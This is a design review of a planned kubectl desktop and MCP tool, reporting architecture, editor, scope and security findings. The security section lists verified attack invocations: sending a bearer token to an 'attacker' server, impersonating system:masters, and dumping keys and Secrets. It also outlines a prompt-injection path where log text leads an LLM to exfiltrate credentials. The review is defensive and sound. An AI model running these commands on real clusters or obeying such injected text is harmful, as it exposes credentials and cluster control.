# Design review findings

Six independent reviewers read the [kubectlman design](2026-12-15-kubectlman-design.md) with no access to the conversation that produced it: architecture, editor/schema, security, stack/delivery, scope/product fit, and a builder check. Most findings were reproduced against a live cluster with kubectl v1.36.1 rather than argued from memory.

This file records what they found. The design document itself is revised separately, once the owner's decisions below are made.

---

## 1. The dominant structural finding

**Four reviewers arrived independently at the same conclusion: the engine should be a long-lived local service, not a library that three clients link against.**

They got there by different routes, which is what makes it credible:

- **Architecture** — one `kubectl proxy` per environment, because process-per-operation re-invokes exec credential helpers.
- **Scope** — a proxy is the only reliable way to capture a trace at all.
- **Builder check** — asked who satisfies the confirmation gate when no GUI is running, and found no answer.
- **Delivery** — the daemon problem dissolves if the daemon *is* the product.

The design deferred "where the engine runs relative to the renderer" to the builder. That was wrong: it is the decision that determines whether the CLI is usable, whether MCP works with the window closed, whether collections can be written by three clients without corruption, and whether the trace exists.

---

## 2. Claims in the design that are false

Each of these was asserted in the design document and does not survive checking.

**"The schema driving completion comes from the same binary running the command, so the two can never disagree."**
`kubectl get --raw` is a passthrough; the schema comes from the *cluster*. Any HTTP client with the same credentials gets identical bytes. The property is real and valuable but belongs to the cluster, not the binary — and it was the stated justification for dropping a Kubernetes client library. (Two reviewers disagreed here; the one that measured it is right.)

**"Perceived performance in the editor is better in Chromium than in WebKitGTK."**
No supporting source exists. It was load-bearing in a decision record, which is the worst place for an unfalsifiable claim. The honest argument — Monaco is developed and tested against Chromium, every Electron editor exercises that path daily, and its failure modes are searchable — is true and sufficient.

**"Choosing Electron retires the project's biggest unknown outright."**
It relocates it. Chromium on Wayland brings fractional-scaling blur (KDE bug 477676, Electron #42200), IME flags, and dead-key input regressions. A YAML editor with fuzzy text is the same class of failure as a blank WebKitGTK window.

**"monaco-yaml over yaml-language-server is the same engine behind VS Code's YAML support."**
`yaml-language-server` is a **devDependency pinned to 1.23.0**, bundled into `yaml.worker.js` at monaco-yaml's build time and imported from internal paths. Upstream is on 2.0.0. The version cannot be chosen, upgraded or patched. In VS Code it is a real out-of-process LSP server on a version you control. The framing was backwards.

**"Nothing about kubectl's surface is hardcoded... new verbs, new CRDs and krew plugins appear in the dropdowns, in completion, and to an LLM."**
False for plugins. A krew plugin is an arbitrary executable with no help contract — verified: `kubectl faketest --help` simply *ran* the plugin. Also false for positional grammar, which exists only as prose usage strings across ~101 leaf commands.

**"Around 150MB installed."**
Real installed Electron apps measure 250–350MB, plus ~57MB per pinned kubectl.

---

## 3. Security: the gate does not bind

All verified live.

- **The verb is not `argv[1]`.** `kubectl -n foo --context=bar get pods` parses flags before the verb.
- **`kubectl <anything>` execs `kubectl-<anything>` from `PATH`.** A name-based classifier cannot classify these even in principle.
- **The dangerous capabilities are global flags on read verbs.**
  - `--as --as-group=system:masters` → `auth whoami` returned `system:masters`.
  - `--profile-output` overwrote a target file *from a `get`*.
  - `--server=https://attacker --insecure-skip-tls-verify get ns` sent the bearer token to an attacker-controlled listener; captured in the clear. (Over plain `http://` client-go withholds it, so the attack needs both flags.)
  - `config view --raw` returned real `client-certificate-data` and `client-key-data`.
  - `get --raw /api/v1/namespaces/kube-system/secrets` returned a `SecretList`, bypassing any resource-kind filter. `--raw` also exists on `create`, `replace` and `delete`.
- **kuberc rewrites the effective command after approval.** Beta since 1.34, read by default from `~/.kube/kuberc`. Verified: a kuberc default changed what `kubectl get ns` returned. Aliases can create new destructive names (they cannot shadow built-ins).
- **`{{var}}` can expand into the verb position**, so a variable from a cloned collection repo becomes `delete ns prod --force`.
- **Reads were never gated at all**, and a cluster's reads include every Secret in it. The entire prompt-injection path — tenant writes injection text into a log line, an engineer asks an LLM to debug it, the LLM exfiltrates credentials — runs without a single dialog.
- **Verbs missing from the list**, each a real incident: `taint` (`--all` evicts the cluster), `rollout restart`/`pause`, `replace --force`, `set`, `label`/`annotate --overwrite` (drop a selector label, silent outage), `create clusterrolebinding`/`create token`, `debug node/x` (host namespaces, host filesystem at `/host`), `run --overrides`, `expose --type=LoadBalancer`, `certificate approve`, `auth reconcile`, `proxy --disable-filter`, `cp`, `attach`, `uncordon`, `edit`, `wait --timeout=0`.
- **Even gated verbs mislead.** `apply --prune` is a mass delete; the dialog would say "apply."
- **MCP elicitation is capability-gated.** Clients must declare support, and servers MUST NOT send unsupported modes. "Always confirms, for every caller" is unenforceable; form schemas are flat and the client renders the UI, so the app does not own the pixels of its own load-bearing surface.
- **Unauthenticated loopback is not a boundary.** No protocol-level sessions since 2026-07-28, so nothing identifies a caller. DNS rebinding reaches it from any web page; `Host` validation, not `Origin`, is the actual defence. A unix socket at `0600` removes the class.
- **Checksums are theatre.** `kubectl.sig` and `kubectl.cert` are published next to every binary (verified HTTP 200) for cosign keyless verification. Also: verify-then-exec is a TOCTOU window, and electron-builder's default Windows install is per-user and user-writable.
- **Windows plugins force `shell: true`** (Node refuses `.bat`/`.cmd` via `spawn` since CVE-2024-27980), which re-opens argument injection.
- **kubeconfig import runs arbitrary binaries.** exec `command` may be relative to the config file's directory, so a repo containing a kubeconfig and a helper is a self-contained payload. Upstream shipped `credentialPluginPolicy` in v1.35 for exactly this; the default is `AllowAll`.
- **`kubectl config view` does not redact exec `args` or `env`** — only tokens and keys. Automatic context-to-environment ingest would copy vendor secrets into files the design says to commit to git.

Handled already, by kubectl rather than by the design: **`Authorization` headers are masked** in trace output. Response bodies are not, and `Impersonate-*` and `Cookie` are not.

---

## 4. The trace cannot be what was promised

- `-v<8`: no bodies. `-v=8`: **truncated to 1024 bytes**. `-v=9`: 10240. `-v=10`: complete, at ~105 klog lines for a trivial `get pods` and ~700KB for one schema fetch.
- At `-v>=7` the response line loses `verb` and `url`, so **request/response correlation is positional** and breaks whenever kubectl fans out.
- Headers use klog's multi-line block form, so no line-oriented parser works.
- The emitting call sites move between releases — and the app deliberately supports arbitrary kubectl versions.

Clean stdout/stderr separation is the one thing that makes any of it tractable.

---

## 5. The editor pipeline fails its own acceptance criteria

Verified against monaco-yaml 5.5.1 and real CRD bundles.

- **Everything after the first `---` is dead.** Association is per *file* (`fileMatch`), not per document. A two-document file produced zero completions and zero diagnostics in document 2. Upstream issue #946, open since v1.15.
- **The obvious workaround produces the "completion that lies" anti-goal.** A combined `oneOf` over 137 GVKs offered `podCIDR`, `awsElasticBlockStore`, `taints` and `unschedulable` under a Deployment's `spec:`, and collapsed all validation into one useless diagnostic. This is also the design's named *fallback* path, so the fallback is broken too.
- **Hover shows the wrong documentation for 21% of fields** — 1,126 of 5,432 — and precisely the structural ones. Kubernetes wraps `$ref`'d properties as `{description, default, allOf:[{$ref}]}`; the hover resolves through the ref and shows the target type's description. Hovering `maxSurge` explains what `IntOrString` is. Completion items for the same field show the right text, so hover and completion disagree.
- **Typos are never flagged.** `additionalProperties: false` appears zero times across 42 group-versions. monaco-yaml's `disableAdditionalProperties` is global, and real CRDs use `x-kubernetes-preserve-unknown-fields`, so the switch is unusable as-is.
- **Tier 3 needs a curated path→kind table.** Nothing in OpenAPI marks an object reference; the only signal is the Go type name and English prose, and it is polymorphic — `LocalObjectReference` serves 10 fields meaning different kinds. **The table cannot cover CRDs**, which inverts the stated reason for taking schemas from the cluster.
- **A Tier 3 lookup can hang forever.** `--request-timeout` defaults to `0` — no timeout. A blackholed API server blocked past 120 seconds. On EKS/GKE/AKS every lookup re-runs the credential plugin, so the per-keystroke floor is hundreds of milliseconds to seconds.
- **Converted schemas offer Go package paths as completion items** (`io.k8s.api.apps.v1.DeploymentSpec`) because no component schema carries a `title`, and `selector`'s insert text writes invalid YAML.
- **monaco-yaml stubs out ajv**, so a bad conversion fails silently rather than erroring.
- **The worker is destroyed after 120s idle and on every schema update**, costing ~300ms of re-resolution, and the lifecycle is not configurable through the public API.
- `x-kubernetes-validations` (CEL) cannot be expressed in JSON Schema — 58 in Gateway API alone, so the editor will accept manifests the apiserver rejects.

Measured and reassuring: size is a memory-and-startup problem, not a responsiveness one. One combined document with shared `$defs` is **1.01MB** against **8.15MB** for naive per-kind bundles; warm completion was 7ms and typing 3ms.

---

## 6. Enhance corrupts data

- **`yaml` writes YAML 1.2; kubectl reads YAML 1.1.** Verified end to end: `COUNTRY: "NO"` re-serialized to `COUNTRY: NO`, which kubectl then read as `false`. `"1.10"` lost precision. A reformat that is *correct* produces a manifest the cluster reads differently.
- **"Coerce types" is always wrong** in `ConfigMap.data`, `Secret.stringData` and `env[].value` — all string-typed by schema.
- **Parse-and-re-serialize destroys** comments and renames anchors, and `toJS()` throws outright on multi-document files.
- **Adding recommended labels breaks anchored manifests.** The common `&labels`/`*labels` idiom means an edit to `metadata.labels` propagates into `spec.selector.matchLabels`, which is immutable — so a manifest that applied cleanly before Enhance now fails, and the diff looks innocuous.
- Synthesizing `part-of` or `component` values is the "completion that lies" anti-goal: they are organisational facts a tool cannot know.

Good news: `yaml`'s `Document` AST round-trips comments, anchors, quote style and block scalars faithfully. The library is fine; "rewrite everything" is the problem.

---

## 7. `kubectl __complete` is the introspection source the design missed

Cobra's completion endpoint, which every shell completion already calls. Verified on v1.36.1:

- `kubectl __complete get --a` → the complete, per-command-correct, **merged** flag list including the globals `--help` omits, each with a description, TSV-formatted, terminated by a directive integer.
- `kubectl __complete get pod --output ""` → the real 14-value `-o` enum.
- `kubectl __complete rollout ""` → the subcommand tree, solving nested subcommands.
- `kubectl __complete config use-context ""` → live context names.
- `kubectl __complete get pods -n kube-system ""` → **live object names**.

`[Debug]` output goes to stderr; stdout is clean. Rich Go completions have shipped through it since v1.22, below any version anyone can still usefully download — a far stronger contract in practice than help text.

Limits: no types or defaults (keep `--help` for those, where the default-value syntax gives five clean shapes), and enums only where kubectl registered a completion function.

---

## 8. Scope

Eighteen major subsystems, of which six are each a multi-month project. Tested against the design's own stated purpose:

- **Serves "understanding what is happening":** the stacked command bar, the copyable resolved command, the trace, field documentation.
- **Serves "easier management" only:** collections, environments, the cluster tree, the version manager.
- **Serves neither:** assertions, the runner, the scripting runtime, the stdio shim, client auto-registration, Enhance.

The last group exists because Postman has it. The analogy was writing the backlog.

Other scope findings:

- **A quarter of kubectl does not fit a request/response pane.** Eleven of 43 top-level commands are streaming, interactive or long-running. `exec -it` needs a PTY (verified: piped stdin gives "Unable to use a TTY"). `port-forward` has no output and must survive tab switches. The superseded v0.1 design had a port-forward session manager; this one deleted it.
- **Interactive credential helpers hard-fail without a TTY** (verified: "exec plugin cannot support interactive mode"). That is the device-code and browser-SSO path.
- **Every error class exits 1**, and `-o json` is ignored for errors — so assertions get roughly one bit from the exit code and the UI must regex English.
- **Assertions reimplement `kubectl wait`.** Three of the four named assertion types are `wait --for=` flags; the fourth is `wc -l`. Worse, a bare assertion is always a race because every mutation is asynchronous, and a *passing* assertion is not evidence either — `condition=Available` can be true mid-rollout.
- **Enhance is a worse version of `kube-score`, `kube-linter`, `kubeconform` and `kubectl-neat`, bundled.**
- **MCP for Kubernetes is the most commoditized thing in the document** — Red Hat's `kubernetes-mcp-server`, `kubectl-mcp-server`, MKP, Kai. All free, none requiring a 300MB app to be running.
- **`.mcpb` bundles** are the existing standard for one-click local MCP installation. The design proposed editing third-party config files instead, while ranking standards second.
- **The genuine gap:** nothing in the field shows you the command it ran and the HTTP it produced. k9s hides it, Lens and Headlamp hide it, the MCP servers hide it twice over. That is unoccupied ground and it is exactly the design's stated purpose — and the design gave it one deferred bullet.
- **Environments are the wrong abstraction.** A Postman environment is a bag of strings with no identity; a kubeconfig context is a binding of endpoint, CA, credential and namespace. Four features need to resolve "which cluster is this." And the obvious user case — one request against ten namespaces in one cluster — is unserved; the runner is N requests × 1 environment.
- **PATH is the most likely first-run failure on every platform.** GUI-launched apps inherit launchd's PATH, not the login shell's, so `gke-gcloud-auth-plugin`, `aws`, `kubelogin` and krew plugins are not found. Best suggestion in the whole review: show the resolved PATH and environment in the trace alongside the resolved command, turning the worst failure mode into the feature the project exists for.
- **Flathub will likely reject this** — a development tool executing host binaries with host credentials is what their requirements exclude, and `flatpak-spawn --host` is the bypass they name. Snap strict confinement cannot call the host's kubectl at all.
- **Auto-update requires macOS signing**, so the Apple Developer Program and notarization gate a core feature rather than polishing it. Windows signing needs FIPS-140-2-L2 hardware keys; unsigned installers rebuild SmartScreen reputation on every release.
- **No run history anywhere in the design**, though "make what happened legible after the fact" is a stated goal. Cheapest high-value feature in the document, and absent.
- Also missing: `kubectl diff` and `--dry-run=server` (present in v0.1, dropped here), RBAC awareness via `auth can-i`, cancellation and timeouts (present in v0.1, dropped here), kubeconfig change detection, `--as` impersonation as a first-class field, and multi-context operation.

---

## 9. What held up

- **Engine as a standalone package, testable without a webview** — right, and for the right reason. The conversion pipeline and the Enhance transforms urgently need fixture tests.
- **In-band MCP capability discovery over one-tool-per-verb** — unambiguously correct. Note that `notifications/tools/list_changed` is unreliable in practice (Cursor CLI ignores it; an open Claude Code issue), but the design survives that because capability data comes from calling a tool, not from the tool list.
- **Cluster OpenAPI over bundled schemas, for CRD coverage** — correct, and for the stated reason.
- **Files on disk, git-friendly** — right call, subject to a concurrency answer and to keeping traces out of the collection directory.
- **Rejecting Tauri/Rust on maintainability, and Wails/Go once `client-go` left** — both sound. Don't reopen.
- **`x-kubernetes-group-version-kind` is on the component schema** in OpenAPI v3, so kind→schema mapping genuinely is derivable without a table. That half of the introspection claim holds.
- **Type inference from `--help` default-value shapes** — five shapes cover all of kubectl.
- **Verb gating with no narrower grant for the LLM** — the simplicity is real, and the design recorded its own counter-argument instead of hiding it. The mechanism is what failed, not the instinct.
- **The Anti-goals section** — the best part of the document, and the section the rest of it most often contradicts. Worth noticing: the anti-goals were written understanding the product; the feature list was written enumerating Postman.
- **Raw subprocess spawn is cheap** — ~23ms. The cost is authentication, not `fork`. Nobody should "optimize" spawning.
